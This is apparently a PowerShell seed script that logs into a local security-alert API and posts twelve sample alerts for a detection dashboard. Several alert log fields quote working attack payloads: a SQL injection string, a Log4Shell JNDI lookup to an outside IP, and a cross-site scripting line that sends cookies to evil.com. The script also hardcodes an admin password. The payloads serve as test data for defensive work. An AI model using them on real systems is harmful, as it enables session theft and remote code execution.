
# Seed script - ingest sample alerts via REST API
$BASE = "http://localhost:8000/api/v1"

# Login
$token = (Invoke-WebRequest -Uri "$BASE/auth/login" -Method POST -ContentType "application/json" -Body '{"username":"admin","password":"Admin123!"}' -UseBasicParsing | Select-Object -ExpandProperty Content | ConvertFrom-Json).access_token
$headers = @{ Authorization = "Bearer $token" }
Write-Host "[OK] Authenticated as admin"

# Sample alerts data
$alerts = @(
    @{ source_ip = "45.33.32.156"; destination_ip = "10.0.1.5"; event_type = "SSH Brute Force"; port = 22; raw_log = "Failed password for root from 45.33.32.156 port 22 ssh2. 2847 attempts in last 60 seconds. brute force detected." },
    @{ source_ip = "192.168.1.250"; destination_ip = "10.0.0.1"; event_type = "SQL Injection Attempt"; port = 3306; raw_log = "SQL injection attempt: SELECT * FROM users WHERE id=1 OR 1=1--; payload detected in POST /api/login" },
    @{ source_ip = "203.0.113.42"; destination_ip = "10.0.2.10"; event_type = "Port Scan"; port = 80; raw_log = "Nmap scan detected from 203.0.113.42. Ports 1-65535 scanned. SYN flood pattern. 2300 packets/s" },
    @{ source_ip = "198.51.100.7"; destination_ip = "10.0.1.20"; event_type = "Malware Download"; port = 443; raw_log = "Malware download attempt detected. URL: https://malicious.example.com/payload.exe. MD5: d41d8cd98f00b204e9800998ecf8427e" },
    @{ source_ip = "10.0.5.15"; destination_ip = "172.16.0.5"; event_type = "Lateral Movement"; port = 445; raw_log = "Suspicious SMB lateral movement. admin$ share accessed from workstation. Pass-the-hash attack suspected." },
    @{ source_ip = "91.108.4.12"; destination_ip = "10.0.3.8"; event_type = "RCE Attempt"; port = 8080; raw_log = "Remote code execution attempt via Log4Shell (CVE-2021-44228). Payload: $\{jndi:ldap://91.108.4.12:1389/exploit\}" },
    @{ source_ip = "10.0.8.100"; destination_ip = "8.8.8.8"; event_type = "Data Exfiltration"; port = 53; raw_log = "DNS data exfiltration detected. Unusually large DNS TXT queries to external server. 45MB transferred in last hour." },
    @{ source_ip = "172.20.10.5"; destination_ip = "10.0.0.1"; event_type = "Privilege Escalation"; port = 0; raw_log = "sudo privilege escalation: user www-data escalated to root via CVE-2023-32629. GTFOBins technique." },
    @{ source_ip = "192.168.100.5"; destination_ip = "10.10.10.1"; event_type = "Failed Login"; port = 22; raw_log = "Failed SSH login for user admin. 3 attempts. Account temporarily locked." },
    @{ source_ip = "203.0.113.15"; destination_ip = "10.0.1.1"; event_type = "XSS Attempt"; port = 443; raw_log = "Reflected XSS detected in search parameter: <script>document.location='http://evil.com/steal?c='+document.cookie</script>" },
    @{ source_ip = "45.79.100.200"; destination_ip = "10.0.2.5"; event_type = "DNS Enumeration"; port = 53; raw_log = "DNS zone transfer requested from external IP. AXFR request for domain corp.internal. Blocked." },
    @{ source_ip = "10.0.3.77"; destination_ip = "192.168.1.1"; event_type = "Policy Violation"; port = 8888; raw_log = "Unauthorized outbound connection detected on non-standard port 8888. Possible command-and-control traffic." }
)

$count = 0
foreach ($a in $alerts) {
    $body = $a | ConvertTo-Json
    try {
        $r = Invoke-WebRequest -Uri "$BASE/alerts/" -Method POST -ContentType "application/json" -Headers $headers -Body $body -UseBasicParsing
        $resp = $r.Content | ConvertFrom-Json
        Write-Host ("[OK] Alert #{0}: {1} -> severity={2} anomaly={3}" -f $resp.id, $resp.event_type, $resp.predicted_severity, $resp.is_anomaly)
        $count++
    }
    catch {
        Write-Host "[ERR]" $a.event_type ":" $_.ErrorDetails.Message
    }
}

Write-Host "`n=== Seeded $count / $($alerts.Count) alerts successfully ==="
Write-Host "Dashboard: http://localhost:3000/dashboard"
